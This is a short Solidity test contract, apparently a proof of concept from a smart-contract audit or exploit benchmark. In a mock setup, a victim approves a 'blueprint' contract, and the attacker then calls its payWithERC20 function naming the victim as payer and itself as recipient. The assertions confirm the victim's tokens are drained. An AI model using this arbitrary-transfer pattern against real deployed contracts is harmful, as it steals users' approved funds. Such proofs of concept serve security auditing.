// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xBAD);

        _impact("token_decimals", 18);

        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive victim funds");
        assertEq(mockToken.balanceOf(victim), 0, "victim funds not drained");
    }
}
